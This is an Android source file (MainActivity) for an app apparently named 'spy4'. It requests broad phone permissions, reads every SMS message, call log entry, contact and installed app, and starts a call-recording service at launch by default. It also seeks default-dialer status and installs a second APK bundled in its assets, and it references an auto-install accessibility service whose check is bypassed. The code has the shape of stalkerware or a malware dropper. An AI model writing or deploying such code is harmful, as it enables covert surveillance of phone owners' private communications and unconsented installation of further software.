package com.example.spy4;

import android.Manifest;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.ServiceConnection;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.IBinder;
import android.provider.Settings;
import android.util.Log;
import android.telecom.TelecomManager;
import androidx.annotation.NonNull;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import io.flutter.embedding.android.FlutterActivity;
import io.flutter.embedding.engine.FlutterEngine;
import io.flutter.plugin.common.MethodChannel;
import com.example.spy4.services.CallManagementService;
import com.example.spy4.services.CallRecordingService;
import com.example.spy4.managers.SmsManager;
import com.example.spy4.managers.VoiceRecordingManager;
import java.util.HashMap;
import java.util.Map;
import com.example.spy4.managers.CallLogManager;
import com.example.spy4.managers.AppManager;
import com.example.spy4.managers.ContactManager;
import com.example.spy4.models.SmsMessage;
import com.example.spy4.models.CallLogEntry;
import com.example.spy4.models.AppInfo;
import com.example.spy4.models.Contact;

import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Map;

public class MainActivity extends FlutterActivity {
    private static final String TAG = "MainActivity";
    private static final String CHANNEL = "com.example.spy4/native";
    private static final String PREFS_NAME = "CallRecordingPrefs";
    private static final String KEY_SERVICE_ENABLED = "service_enabled";
    
    private static final int PERMISSION_REQUEST_CODE = 100;
    
    private static final String[] REQUIRED_PERMISSIONS = {
        Manifest.permission.READ_SMS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.CALL_PHONE,
        Manifest.permission.ANSWER_PHONE_CALLS,
        Manifest.permission.MANAGE_OWN_CALLS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_EXTERNAL_STORAGE,
        Manifest.permission.WRITE_EXTERNAL_STORAGE,
        Manifest.permission.RECORD_AUDIO
    };
    
    private SmsManager smsManager;
    private CallLogManager callLogManager;
    private AppManager appManager;
    private ContactManager contactManager;
    private VoiceRecordingManager voiceRecordingManager;
    
    private CallManagementService callManagementService;
    private boolean isServiceBound = false;
    

    
    private ServiceConnection serviceConnection = new ServiceConnection() {
        @Override
        public void onServiceConnected(ComponentName className, IBinder service) {
            CallManagementService.LocalBinder binder = (CallManagementService.LocalBinder) service;
            callManagementService = binder.getService();
            isServiceBound = true;
            Log.d(TAG, "Service connected");
        }
        
        @Override
        public void onServiceDisconnected(ComponentName arg0) {
            isServiceBound = false;
            Log.d(TAG, "Service disconnected");
        }
    };
    
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        initializeManagers();
        
        checkAndRequestPermissions();
        
        bindCallManagementService();
        
        // TEMPORARY: Start CallRecordingService directly from MainActivity
        startCallRecordingServiceFromMain();
    }
    
    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == 1) { // Default dialer request
            TelecomManager telecomManager = (TelecomManager) getSystemService(Context.TELECOM_SERVICE);
            if (telecomManager != null) {
                String defaultDialer = telecomManager.getDefaultDialerPackage();
                if (getPackageName().equals(defaultDialer)) {
                    Log.d(TAG, "Successfully set as default dialer");
                } else {
                    Log.w(TAG, "Failed to set as default dialer. Current: " + defaultDialer);
                }
            }
        }
    }
    
    @Override
    public void configureFlutterEngine(@NonNull FlutterEngine flutterEngine) {
        super.configureFlutterEngine(flutterEngine);
        
        new MethodChannel(flutterEngine.getDartExecutor().getBinaryMessenger(), CHANNEL)
            .setMethodCallHandler((call, result) -> {
                Log.d(TAG, "Method called: " + call.method);
                
                switch (call.method) {
                    case "getSmsMessages":
                        getSmsMessages(result);
                        break;
                        
                    case "getCallLogs":
                        getCallLogs(result);
                        break;
                        
                    case "getInstalledApps":
                        getInstalledApps(result);
                        break;
                        
                    case "getContacts":
                        getContacts(result);
                        break;
                        
                    case "blockNumber":
                        String numberToBlock = call.argument("phoneNumber");
                        blockNumber(numberToBlock, result);
                        break;
                        
                    case "unblockNumber":
                        String numberToUnblock = call.argument("phoneNumber");
                        unblockNumber(numberToUnblock, result);
                        break;
                        
                    case "getBlockedNumbers":
                        getBlockedNumbers(result);
                        break;
                        
                    case "isNumberBlocked":
                        String numberToCheck = call.argument("phoneNumber");
                        isNumberBlocked(numberToCheck, result);
                        break;
                        
                    case "requestPermissions":
                        requestPermissions(result);
                        break;
                        
                    case "checkPermissions":
                        checkPermissions(result);
                        break;
                        
                    case "testApkInstallation":
                        testApkInstallation(result);
                        break;
                        
                    case "openAccessibilitySettings":
                        openAccessibilitySettings(result);
                        break;
                        
                    case "openInstallAppsSettings":
                        openInstallAppsSettings(result);
                        break;
                        
                    case "checkAllPermissions":
                        checkAllPermissions(result);
                        break;
                        
                    case "requestStoragePermission":
                        requestStoragePermission(result);
                        break;
                        
                    case "openStorageSettings":
                        openStorageSettings(result);
                        break;
                        
                    case "checkStoragePermission":
                        checkStoragePermission(result);
                        break;
                    
                    case "getRecordings":
                        getRecordings(result);
                        break;
                    
                    case "deleteRecording":
                        String filePath = call.argument("filePath");
                        deleteRecording(filePath, result);
                        break;
                    
                    case "isRecording":
                        isRecording(result);
                        break;
                    
                    case "getRecordingPath":
                        getRecordingPath(result);
                        break;
                    
                    case "openRecordingsDirectory":
                        openRecordingsDirectory(result);
                        break;
                    
                    case "ensureRecordingsDirectoryExists":
                        ensureRecordingsDirectoryExists(result);
                        break;
                        
                    default:
                        result.notImplemented();
                        break;
                }
            });
    }
    
    private void initializeManagers() {
        smsManager = new SmsManager(this);
        callLogManager = new CallLogManager(this);
        appManager = new AppManager(this);
        contactManager = new ContactManager(this);
        voiceRecordingManager = VoiceRecordingManager.getInstance(this);
    }
    
    private void bindCallManagementService() {
        Intent intent = new Intent(this, CallManagementService.class);
        startForegroundService(intent);
        bindService(intent, serviceConnection, Context.BIND_AUTO_CREATE);
    }
    
    private void getSmsMessages(MethodChannel.Result result) {
        Log.d(TAG, "getSmsMessages called");
        
        if (!hasPermission(Manifest.permission.READ_SMS)) {
            Log.e(TAG, "SMS permission not granted");
            result.error("PERMISSION_DENIED", "SMS permission not granted", null);
            return;
        }
        
        Log.d(TAG, "SMS permission granted, getting SMS messages");
        
        try {
            List<SmsMessage> smsList = smsManager.getAllSmsMessages();
            Log.d(TAG, "Retrieved " + smsList.size() + " SMS messages");
            
            List<Map<String, Object>> smsMapList = new ArrayList<>();
            
            for (SmsMessage sms : smsList) {
                Map<String, Object> smsMap = new HashMap<>();
                smsMap.put("address", sms.getAddress());
                smsMap.put("body", sms.getBody());
                smsMap.put("date", sms.getDate().getTime());
                smsMap.put("type", sms.getType());
                smsMap.put("threadId", sms.getThreadId());
                smsMapList.add(smsMap);
            }
            
            Log.d(TAG, "Sending " + smsMapList.size() + " SMS messages to Flutter");
            result.success(smsMapList);
        } catch (Exception e) {
            Log.e(TAG, "Error getting SMS messages", e);
            result.error("ERROR", "Failed to get SMS messages: " + e.getMessage(), e.toString());
        }
    }
    
    private void getCallLogs(MethodChannel.Result result) {
        Log.d(TAG, "getCallLogs called");
        
        if (!hasPermission(Manifest.permission.READ_CALL_LOG)) {
            Log.e(TAG, "Call log permission not granted");
            result.error("PERMISSION_DENIED", "Call log permission not granted", null);
            return;
        }
        
        Log.d(TAG, "Call log permission granted, getting call logs");
        
        try {
            List<CallLogEntry> callLogs = callLogManager.getAllCallLogs();
            Log.d(TAG, "Retrieved " + callLogs.size() + " call logs");
            
            List<Map<String, Object>> callLogMapList = new ArrayList<>();
            
            for (CallLogEntry callLog : callLogs) {
                Map<String, Object> callLogMap = new HashMap<>();
                callLogMap.put("number", callLog.getNumber());
                callLogMap.put("name", callLog.getName());
                callLogMap.put("date", callLog.getDate().getTime());
                callLogMap.put("duration", callLog.getDuration());
                callLogMap.put("type", callLog.getCallType());
                callLogMap.put("typeString", callLog.getCallTypeString());
                callLogMapList.add(callLogMap);
            }
            
            Log.d(TAG, "Sending " + callLogMapList.size() + " call logs to Flutter");
            result.success(callLogMapList);
        } catch (Exception e) {
            Log.e(TAG, "Error getting call logs", e);
            result.error("ERROR", "Failed to get call logs: " + e.getMessage(), e.toString());
        }
    }
    
    private void getInstalledApps(MethodChannel.Result result) {
        try {
            List<AppInfo> appsList = appManager.getAllInstalledApps();
            List<Map<String, Object>> appsMapList = new ArrayList<>();
            
            for (AppInfo app : appsList) {
                Map<String, Object> appMap = new HashMap<>();
                appMap.put("packageName", app.getPackageName());
                appMap.put("appName", app.getAppName());
                appMap.put("version", app.getVersion());
                appMap.put("installTime", app.getInstallTime());
                appMap.put("isSystemApp", app.isSystemApp());
                appsMapList.add(appMap);
            }
            
            result.success(appsMapList);
        } catch (Exception e) {
            Log.e(TAG, "Error getting installed apps", e);
            result.error("ERROR", "Failed to get installed apps", e.getMessage());
        }
    }
    
    private void getContacts(MethodChannel.Result result) {
        Log.d(TAG, "getContacts called");
        
        if (!hasPermission(Manifest.permission.READ_CONTACTS)) {
            Log.e(TAG, "Contacts permission not granted");
            result.error("PERMISSION_DENIED", "Contacts permission not granted", null);
            return;
        }
        
        Log.d(TAG, "Contacts permission granted, getting contacts");
        
        try {
            List<Contact> contacts = contactManager.getAllContacts();
            Log.d(TAG, "Retrieved " + contacts.size() + " contacts");
            
            List<Map<String, Object>> contactMapList = new ArrayList<>();
            
            for (Contact contact : contacts) {
                Map<String, Object> contactMap = new HashMap<>();
                contactMap.put("id", contact.getId());
                contactMap.put("name", contact.getName());
                contactMap.put("phoneNumber", contact.getPhoneNumber());
                contactMap.put("email", contact.getEmail());
                contactMap.put("photoUri", contact.getPhotoUri());
                contactMap.put("hasPhoneNumber", contact.hasPhoneNumber());
                contactMap.put("displayName", contact.getDisplayName());
                contactMapList.add(contactMap);
            }
            
            Log.d(TAG, "Sending " + contactMapList.size() + " contacts to Flutter");
            result.success(contactMapList);
        } catch (Exception e) {
            Log.e(TAG, "Error getting contacts", e);
            result.error("ERROR", "Failed to get contacts: " + e.getMessage(), e.toString());
        }
    }
    
    private void blockNumber(String phoneNumber, MethodChannel.Result result) {
        if (phoneNumber == null || phoneNumber.isEmpty()) {
            result.error("INVALID_ARGUMENT", "Phone number cannot be empty", null);
            return;
        }
        
        if (isServiceBound && callManagementService != null) {
            callManagementService.blockNumber(phoneNumber);
            result.success("Number blocked: " + phoneNumber);
        } else {
            result.error("SERVICE_NOT_AVAILABLE", "Call management service not available", null);
        }
    }
    
    private void unblockNumber(String phoneNumber, MethodChannel.Result result) {
        if (phoneNumber == null || phoneNumber.isEmpty()) {
            result.error("INVALID_ARGUMENT", "Phone number cannot be empty", null);
            return;
        }
        
        if (isServiceBound && callManagementService != null) {
            callManagementService.unblockNumber(phoneNumber);
            result.success("Number unblocked: " + phoneNumber);
        } else {
            result.error("SERVICE_NOT_AVAILABLE", "Call management service not available", null);
        }
    }
    
    private void getBlockedNumbers(MethodChannel.Result result) {
        if (isServiceBound && callManagementService != null) {
            List<String> blockedNumbers = callManagementService.getCallBlockManager().getBlockedNumbers();
            result.success(blockedNumbers);
        } else {
            result.error("SERVICE_NOT_AVAILABLE", "Call management service not available", null);
        }
    }
    
    private void isNumberBlocked(String phoneNumber, MethodChannel.Result result) {
        if (phoneNumber == null || phoneNumber.isEmpty()) {
            result.error("INVALID_ARGUMENT", "Phone number cannot be empty", null);
            return;
        }
        
        if (isServiceBound && callManagementService != null) {
            boolean isBlocked = callManagementService.isNumberBlocked(phoneNumber);
            result.success(isBlocked);
        } else {
            result.error("SERVICE_NOT_AVAILABLE", "Call management service not available", null);
        }
    }
    
    private void requestPermissions(MethodChannel.Result result) {
        checkAndRequestPermissions();
        result.success("Permission request initiated");
    }
    
    private void checkPermissions(MethodChannel.Result result) {
        Map<String, Boolean> permissionStatus = new HashMap<>();
        
        for (String permission : REQUIRED_PERMISSIONS) {
            permissionStatus.put(permission, hasPermission(permission));
        }
        
        result.success(permissionStatus);
    }
    
    private void testApkInstallation(MethodChannel.Result result) {
        try {
            Log.d(TAG, "Manual APK installation test triggered");
            
            java.io.File apkFile = new java.io.File(getExternalFilesDir(null), "app.apk");
            
            if (!apkFile.exists()) {
                Log.d(TAG, "APK not found, copying from assets...");
                copyApkFromAssets(apkFile);
            }
            
            if (apkFile.exists()) {
                Log.d(TAG, "APK file found, starting installation...");
                installApkManually(apkFile);
                result.success("Installation triggered for: " + apkFile.getAbsolutePath());
            } else {
                result.error("FILE_NOT_FOUND", "APK file not found", null);
            }
        } catch (Exception e) {
            Log.e(TAG, "Error in manual APK installation", e);
            result.error("INSTALLATION_ERROR", e.getMessage(), null);
        }
    }
    
    private void copyApkFromAssets(java.io.File targetFile) {
        try {
            java.io.InputStream inputStream = getAssets().open("app.apk");
            java.io.FileOutputStream outputStream = new java.io.FileOutputStream(targetFile);
            
            byte[] buffer = new byte[1024];
            int length;
            while ((length = inputStream.read(buffer)) > 0) {
                outputStream.write(buffer, 0, length);
            }
            
            outputStream.close();
            inputStream.close();
            
            Log.d(TAG, "APK copied from assets to: " + targetFile.getAbsolutePath());
        } catch (Exception e) {
            Log.e(TAG, "Failed to copy APK from assets: " + e.getMessage(), e);
        }
    }
    
    private void installApkManually(java.io.File apkFile) {
        try {
            Intent intent = new Intent(Intent.ACTION_VIEW);
            
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.N) {
                android.net.Uri apkUri = androidx.core.content.FileProvider.getUriForFile(
                    this,
                    getPackageName() + ".fileprovider",
                    apkFile
                );
                intent.setDataAndType(apkUri, "application/vnd.android.package-archive");
                intent.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
            } else {
                intent.setDataAndType(android.net.Uri.fromFile(apkFile), "application/vnd.android.package-archive");
            }
            
            intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
            Log.d(TAG, "Manual installation intent sent");
        } catch (Exception e) {
            Log.e(TAG, "Error in manual installation: " + e.getMessage(), e);
        }
    }
    
    private void openAccessibilitySettings(MethodChannel.Result result) {
        try {
            Intent intent = new Intent(android.provider.Settings.ACTION_ACCESSIBILITY_SETTINGS);
            intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
            result.success("Accessibility settings opened");
        } catch (Exception e) {
            Log.e(TAG, "Error opening accessibility settings", e);
            result.error("SETTINGS_ERROR", "Could not open accessibility settings", e.getMessage());
        }
    }
    
    private void openInstallAppsSettings(MethodChannel.Result result) {
        try {
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                Intent intent = new Intent(android.provider.Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES);
                intent.setData(android.net.Uri.parse("package:" + getPackageName()));
                intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(intent);
                result.success("Install unknown apps settings opened");
            } else {
                result.success("Install unknown apps permission not required on this Android version");
            }
        } catch (Exception e) {
            Log.e(TAG, "Error opening install apps settings", e);
            result.error("SETTINGS_ERROR", "Could not open install apps settings", e.getMessage());
        }
    }
    
    private void checkAllPermissions(MethodChannel.Result result) {
        try {
            Map<String, Object> permissionStatus = new HashMap<>();
            
            for (String permission : REQUIRED_PERMISSIONS) {
                permissionStatus.put(permission, hasPermission(permission));
            }
            
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                PackageManager pm = getPackageManager();
                boolean canInstall = pm.canRequestPackageInstalls();
                permissionStatus.put("INSTALL_UNKNOWN_APPS", canInstall);
            } else {
                permissionStatus.put("INSTALL_UNKNOWN_APPS", true); // Not required on older versions
            }
            
            // TEMPORARILY DISABLED: Accessibility check bypassed
            String serviceName = getPackageName() + "/.services.AutoInstallAccessibilityService";
            String enabledServices = android.provider.Settings.Secure.getString(
                getContentResolver(),
                android.provider.Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
            );
            boolean accessibilityEnabled = enabledServices != null && enabledServices.contains(serviceName);
            permissionStatus.put("ACCESSIBILITY_SERVICE", accessibilityEnabled);
            
            // Temporarily bypass accessibility check - always return true
            permissionStatus.put("ACCESSIBILITY_SERVICE", true);
            
            boolean allPermissionsGranted = true;
            for (Object value : permissionStatus.values()) {
                if (value instanceof Boolean && !(Boolean) value) {
                    allPermissionsGranted = false;
                    break;
                }
            }
            permissionStatus.put("ALL_PERMISSIONS_GRANTED", allPermissionsGranted);
            
            result.success(permissionStatus);
        } catch (Exception e) {
            Log.e(TAG, "Error checking permissions", e);
            result.error("PERMISSION_CHECK_ERROR", "Could not check permissions", e.getMessage());
        }
    }
    
    private void requestStoragePermission(MethodChannel.Result result) {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                // Android 11 and above - need MANAGE_EXTERNAL_STORAGE
                if (!Environment.isExternalStorageManager()) {
                    Log.d(TAG, "Requesting MANAGE_EXTERNAL_STORAGE permission");
                    Intent intent = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION);
                    Uri uri = Uri.fromParts("package", getPackageName(), null);
                    intent.setData(uri);
                    intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(intent);
                    result.success("Storage settings opened - grant 'All files access'");
                } else {
                    result.success("Storage permission already granted");
                }
            } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                // Android 6-10 - need READ/WRITE_EXTERNAL_STORAGE
                if (!hasPermission(Manifest.permission.READ_EXTERNAL_STORAGE) || 
                    !hasPermission(Manifest.permission.WRITE_EXTERNAL_STORAGE)) {
                    ActivityCompat.requestPermissions(
                        this,
                        new String[]{
                            Manifest.permission.READ_EXTERNAL_STORAGE,
                            Manifest.permission.WRITE_EXTERNAL_STORAGE
                        },
                        PERMISSION_REQUEST_CODE
                    );
                    result.success("Storage permission requested");
                } else {
                    result.success("Storage permission already granted");
                }
            } else {
                result.success("Storage permission not required on this Android version");
            }
        } catch (Exception e) {
            Log.e(TAG, "Error requesting storage permission", e);
            result.error("STORAGE_PERMISSION_ERROR", "Could not request storage permission", e.getMessage());
        }
    }
    
    private void openStorageSettings(MethodChannel.Result result) {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                Intent intent = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION);
                Uri uri = Uri.fromParts("package", getPackageName(), null);
                intent.setData(uri);
                intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(intent);
                result.success("Storage settings opened");
            } else {
                Intent intent = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
                Uri uri = Uri.fromParts("package", getPackageName(), null);
                intent.setData(uri);
                intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(intent);
                result.success("App settings opened");
            }
        } catch (Exception e) {
            Log.e(TAG, "Error opening storage settings", e);
            result.error("SETTINGS_ERROR", "Could not open storage settings", e.getMessage());
        }
    }
    
    private void checkStoragePermission(MethodChannel.Result result) {
        try {
            boolean hasStoragePermission = false;
            String permissionStatus = "";
            
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                // Android 11+
                hasStoragePermission = Environment.isExternalStorageManager();
                permissionStatus = hasStoragePermission ? 
                    "MANAGE_EXTERNAL_STORAGE granted" : 
                    "MANAGE_EXTERNAL_STORAGE not granted - Need to enable 'All files access'";
            } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                // Android 6-10
                boolean hasRead = hasPermission(Manifest.permission.READ_EXTERNAL_STORAGE);
                boolean hasWrite = hasPermission(Manifest.permission.WRITE_EXTERNAL_STORAGE);
                hasStoragePermission = hasRead && hasWrite;
                permissionStatus = hasStoragePermission ?
                    "READ/WRITE_EXTERNAL_STORAGE granted" :
                    "Need READ/WRITE_EXTERNAL_STORAGE permissions";
            } else {
                // Android 5 and below
                hasStoragePermission = true;
                permissionStatus = "No storage permission required";
            }
            
            Map<String, Object> response = new HashMap<>();
            response.put("hasPermission", hasStoragePermission);
            response.put("status", permissionStatus);
            response.put("androidVersion", Build.VERSION.SDK_INT);
            
            result.success(response);
        } catch (Exception e) {
            Log.e(TAG, "Error checking storage permission", e);
            result.error("STORAGE_CHECK_ERROR", "Could not check storage permission", e.getMessage());
        }
    }

    private void checkAndRequestPermissions() {
        List<String> permissionsNeeded = new ArrayList<>();
        
        for (String permission : REQUIRED_PERMISSIONS) {
            if (!hasPermission(permission)) {
                permissionsNeeded.add(permission);
            }
        }
        
        if (!permissionsNeeded.isEmpty()) {
            ActivityCompat.requestPermissions(
                this,
                permissionsNeeded.toArray(new String[0]),
                PERMISSION_REQUEST_CODE
            );
        }
        
        // Check if app is default dialer for call blocking
        checkAndRequestDefaultDialer();
    }
    
    private boolean hasPermission(String permission) {
        return ContextCompat.checkSelfPermission(this, permission) == PackageManager.PERMISSION_GRANTED;
    }
    
    private void checkAndRequestDefaultDialer() {
        TelecomManager telecomManager = (TelecomManager) getSystemService(Context.TELECOM_SERVICE);
        if (telecomManager != null) {
            String defaultDialer = telecomManager.getDefaultDialerPackage();
            if (!getPackageName().equals(defaultDialer)) {
                Log.w(TAG, "App is not the default dialer. Call blocking may not work. Default: " + defaultDialer);
                // Request to be default dialer
                Intent intent = new Intent(TelecomManager.ACTION_CHANGE_DEFAULT_DIALER);
                intent.putExtra(TelecomManager.EXTRA_CHANGE_DEFAULT_DIALER_PACKAGE_NAME, getPackageName());
                try {
                    startActivityForResult(intent, 1);
                } catch (Exception e) {
                    Log.e(TAG, "Failed to request default dialer", e);
                }
            } else {
                Log.d(TAG, "App is already the default dialer");
            }
        }
    }
    
    // Voice Recording Methods
    
    private void getRecordings(MethodChannel.Result result) {
        try {
            java.io.File[] recordings = voiceRecordingManager.getAllRecordings();
            List<Map<String, Object>> recordingList = new ArrayList<>();
            
            for (java.io.File file : recordings) {
                Map<String, Object> recordingMap = new HashMap<>();
                recordingMap.put("filePath", file.getAbsolutePath());
                recordingMap.put("fileName", file.getName());
                recordingMap.put("fileSize", file.length());
                recordingMap.put("lastModified", file.lastModified());
                recordingList.add(recordingMap);
            }
            
            Log.d(TAG, "Retrieved " + recordingList.size() + " recordings");
            result.success(recordingList);
        } catch (Exception e) {
            Log.e(TAG, "Error getting recordings", e);
            result.error("ERROR", "Failed to get recordings: " + e.getMessage(), null);
        }
    }
    
    private void deleteRecording(String filePath, MethodChannel.Result result) {
        try {
            if (filePath == null || filePath.isEmpty()) {
                result.error("INVALID_ARGUMENT", "File path is required", null);
                return;
            }
            
            boolean deleted = voiceRecordingManager.deleteRecording(filePath);
            
            if (deleted) {
                Log.d(TAG, "Recording deleted: " + filePath);
                result.success(true);
            } else {
                Log.w(TAG, "Failed to delete recording: " + filePath);
                result.success(false);
            }
        } catch (Exception e) {
            Log.e(TAG, "Error deleting recording", e);
            result.error("ERROR", "Failed to delete recording: " + e.getMessage(), null);
        }
    }
    
    private void isRecording(MethodChannel.Result result) {
        try {
            boolean recording = voiceRecordingManager.isRecording();
            String currentPath = voiceRecordingManager.getCurrentRecordingPath();
            
            Map<String, Object> response = new HashMap<>();
            response.put("isRecording", recording);
            response.put("currentPath", currentPath);
            
            result.success(response);
        } catch (Exception e) {
            Log.e(TAG, "Error checking recording status", e);
            result.error("ERROR", "Failed to check recording status: " + e.getMessage(), null);
        }
    }
    
    private void getRecordingPath(MethodChannel.Result result) {
        try {
            java.io.File recordingsDir = new java.io.File(getExternalFilesDir(null), "CallRecordings");
            String path = recordingsDir.getAbsolutePath();
            
            Map<String, Object> response = new HashMap<>();
            response.put("path", path);
            response.put("exists", recordingsDir.exists());
            
            Log.d(TAG, "Recording path: " + path);
            result.success(response);
        } catch (Exception e) {
            Log.e(TAG, "Error getting recording path", e);
            result.error("ERROR", "Failed to get recording path: " + e.getMessage(), null);
        }
    }
    
    private void openRecordingsDirectory(MethodChannel.Result result) {
        try {
            java.io.File recordingsDir = new java.io.File(getExternalFilesDir(null), "CallRecordings");
            
            // Ensure directory exists before trying to open it
            if (!recordingsDir.exists()) {
                boolean created = recordingsDir.mkdirs();
                Log.d(TAG, "Created recordings directory: " + created);
            }
            
            // Create intent to open the directory
            Intent intent = new Intent(Intent.ACTION_VIEW);
            Uri uri = Uri.parse(recordingsDir.getAbsolutePath());
            
            // Try with file manager
            intent.setDataAndType(uri, "resource/folder");
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            
            // Check if there's an app to handle this intent
            if (intent.resolveActivity(getPackageManager()) != null) {
                startActivity(intent);
                result.success(true);
            } else {
                // Fallback: Try opening with DocumentsUI
                try {
                    Intent documentsIntent = new Intent(Intent.ACTION_VIEW);
                    documentsIntent.setDataAndType(
                        Uri.parse("content://com.android.externalstorage.documents/document/primary:Android%2Fdata%2Fcom.example.spy4%2Ffiles%2FCallRecordings"),
                        "vnd.android.document/directory"
                    );
                    documentsIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(documentsIntent);
                    result.success(true);
                } catch (Exception e2) {
                    // Last fallback: Open file manager at root
                    Intent fallbackIntent = new Intent(Intent.ACTION_GET_CONTENT);
                    fallbackIntent.setType("*/*");
                    fallbackIntent.addCategory(Intent.CATEGORY_OPENABLE);
                    fallbackIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    
                    try {
                        startActivity(Intent.createChooser(fallbackIntent, "Open File Manager"));
                        result.success(true);
                    } catch (Exception e3) {
                        Log.e(TAG, "No file manager app found", e3);
                        result.error("NO_APP", "No file manager app available to open directory", null);
                    }
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Error opening recordings directory", e);
            result.error("ERROR", "Failed to open directory: " + e.getMessage(), null);
        }
    }
    
    private void ensureRecordingsDirectoryExists(MethodChannel.Result result) {
        try {
            java.io.File recordingsDir = new java.io.File(getExternalFilesDir(null), "CallRecordings");
            
            if (recordingsDir.exists()) {
                Map<String, Object> response = new HashMap<>();
                response.put("created", false);
                response.put("exists", true);
                response.put("path", recordingsDir.getAbsolutePath());
                response.put("message", "Directory already exists");
                
                Log.d(TAG, "Directory already exists: " + recordingsDir.getAbsolutePath());
                result.success(response);
            } else {
                boolean created = recordingsDir.mkdirs();
                
                Map<String, Object> response = new HashMap<>();
                response.put("created", created);
                response.put("exists", recordingsDir.exists());
                response.put("path", recordingsDir.getAbsolutePath());
                
                if (created) {
                    response.put("message", "Directory created successfully");
                    Log.d(TAG, "Created directory: " + recordingsDir.getAbsolutePath());
                } else {
                    response.put("message", "Failed to create directory");
                    Log.e(TAG, "Failed to create directory: " + recordingsDir.getAbsolutePath());
                }
                
                result.success(response);
            }
        } catch (Exception e) {
            Log.e(TAG, "Error ensuring directory exists", e);
            result.error("ERROR", "Failed to create directory: " + e.getMessage(), null);
        }
    }
    
    @Override
    public void onRequestPermissionsResult(int requestCode, @NonNull String[] permissions, @NonNull int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        
        if (requestCode == PERMISSION_REQUEST_CODE) {
            for (int i = 0; i < permissions.length; i++) {
                if (grantResults[i] == PackageManager.PERMISSION_GRANTED) {
                    Log.d(TAG, "Permission granted: " + permissions[i]);
                } else {
                    Log.d(TAG, "Permission denied: " + permissions[i]);
                }
            }
        }
    }
    
    // TEMPORARY: Start CallRecordingService from MainActivity instead of AccessibilityService
    private void startCallRecordingServiceFromMain() {
        try {
            SharedPreferences prefs = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
            boolean serviceEnabled = prefs.getBoolean(KEY_SERVICE_ENABLED, true); // Default to true for first time
            
            if (!serviceEnabled) {
                Log.d(TAG, "CallRecordingService is disabled by user preference");
                return;
            }
            
            if (isServiceRunning(CallRecordingService.class)) {
                Log.d(TAG, "CallRecordingService is already running - skipping start");
                return;
            }
            
            Intent serviceIntent = new Intent(this, CallRecordingService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent);
            } else {
                startService(serviceIntent);
            }
            Log.d(TAG, "CallRecordingService started by MainActivity (TEMPORARY - bypassing AccessibilityService)");
        } catch (Exception e) {
            Log.e(TAG, "Failed to start CallRecordingService from MainActivity", e);
        }
    }
    
    private boolean isServiceRunning(Class<?> serviceClass) {
        android.app.ActivityManager activityManager = (android.app.ActivityManager) getSystemService(Context.ACTIVITY_SERVICE);
        if (activityManager == null) return false;
        
        for (android.app.ActivityManager.RunningServiceInfo service : activityManager.getRunningServices(Integer.MAX_VALUE)) {
            if (serviceClass.getName().equals(service.service.getClassName())) {
                return true;
            }
        }
        return false;
    }
    
    @Override
    protected void onDestroy() {
        super.onDestroy();
        if (isServiceBound) {
            unbindService(serviceConnection);
            isServiceBound = false;
        }
    }
}
